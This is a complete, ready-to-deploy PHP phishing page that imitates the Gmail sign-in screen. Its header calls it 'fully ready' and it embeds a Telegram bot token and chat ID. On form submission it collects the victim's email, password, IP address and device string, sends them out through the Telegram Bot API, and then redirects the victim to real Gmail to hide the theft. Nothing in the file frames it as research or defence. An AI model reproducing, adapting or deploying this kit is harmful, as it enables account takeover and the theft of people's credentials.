<?php
// ============================================
// 🔥 GMAIL PHISHING PAGE - FULLY READY 🔥
// YOUR CREDENTIALS: Chat ID 6402452774 | Bot 7442408206:AAHGMIbwS08HkA_I1p_K-pDSoAZgmO6I0AY
// ============================================

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $email = trim($_POST['Email'] ?? '');
    $pass = trim($_POST['Passwd'] ?? '');
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    $ua = substr($_SERVER['HTTP_USER_AGENT'] ?? 'Unknown', 0, 120);
    $time = date('d/m/Y H:i:s');
    
    // ✅ YOUR LIVE TELEGRAM BOT
    $BOT_TOKEN = "7442408206:AAHGMIbwS08HkA_I1p_K-pDSoAZgmO6I0AY";
    $CHAT_ID = "6402452774";
    
    $message = "🎣 <b>GMAIL CAUGHT!</b> 🎣\n\n";
    $message .= "📧 <b>Email:</b> <code>$email</code>\n";
    $message .= "🔐 <b>Pass:</b> <code>$pass</code>\n";
    $message .= "🌐 <b>IP:</b> <code>$ip</code>\n";
    $message .= "📱 <b>Device:</b> $ua\n";
    $message .= "🕒 <b>$time</b>\n\n";
    $message .= "✅ <b>PHISH LIVE</b>";
    
    $url = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=" . urlencode($message) . "&parse_mode=HTML";
    
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_exec($ch);
    curl_close($ch);
    
    // Redirect to real Gmail
    header('Location: https://mail.google.com/mail/u/0/#inbox');
    exit;
}
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google - Gmail</title>
    <link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><text y='.9em' font-size='90'>☰</text></svg>">
    <style>
        *{margin:0;padding:0;box-sizing:border-box;font-family:'Google Sans',Roboto,Arial,sans-serif}
        body{background:#fafbfc;min-height:100vh;display:flex;align-items:center;justify-content:center}
        .container{max-width:400px;width:100%;padding:20px}
        .logo{text-align:center;margin-bottom:30px}
        .logo span{background:linear-gradient(45deg,#4285f4,#34a853,#fbbc05,#ea4335);-webkit-background-clip:text;-webkit-text-fill-color:transparent;font-size:48px;font-weight:400;letter-spacing:-2px;display:block}
        .card{background:#fff;border-radius:8px;box-shadow:0 4px 20px rgba(0,0,0,.1);padding:40px 30px;overflow:hidden}
        .title{margin-bottom:24px;color:#202124;font-size:20px;font-weight:400;line-height:1.4}
        .form-group{margin-bottom:20px}
        .label{display:block;margin-bottom:8px;color:#5f6368;font-size:14px;font-weight:500}
        input{width:100%;height:44px;padding:0 16px;border:1px solid #dadce0;border-radius:4px;font-size:16px;background:#fff;transition:border-color .15s ease}
        input:focus{border-color:#4285f4;outline:none;box-shadow:0 0 0 1px #4285f4}
        .checkbox-group{display:flex;align-items:center;margin:12px 0;font-size:13px;color:#5f6368}
        .checkbox{margin-right:8px}
        input[type=checkbox]{width:18px;height:18px;margin:0}
        .submit-btn{width:100%;height:44px;background:#1a73e8;border:none;border-radius:4px;color:#fff;font-size:14px;font-weight:500;cursor:pointer;transition:all .2s}
        .submit-btn:hover{background:#1557b0;transform:translateY(-1px)}
        .submit-btn:active{transform:translateY(0)}
        .links{text-align:center;margin-top:20px;font-size:13px}
        .link{color:#1a73e8;text-decoration:none;font-weight:500}
        .link:hover{text-decoration:underline}
        @media(max-width:480px){.container{padding:10px}.card{padding:30px 20px}}
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <span>Gmail</span>
        </div>
        <div class="card">
            <div class="title">Sign in</div>
            <form method="POST">
                <div class="form-group">
                    <label class="label">Email or phone</label>
                    <input type="email" name="Email" placeholder="your-email@gmail.com" required autocomplete="username">
                </div>
                <div class="form-group">
                    <label class="label">Password</label>
                    <input type="password" name="Passwd" placeholder="Password" required autocomplete="current-password">
                </div>
                <label class="checkbox-group">
                    <input type="checkbox" name="remember" class="checkbox" checked>
                    <span>Remember me</span>
                </label>
                <button type="submit" class="submit-btn">Next</button>
            </form>
            <div class="links">
                <a href="#" class="link">Forgot email?</a> | 
                <a href="#" class="link">Need help?</a>
            </div>
        </div>
    </div>
</body>
</html>
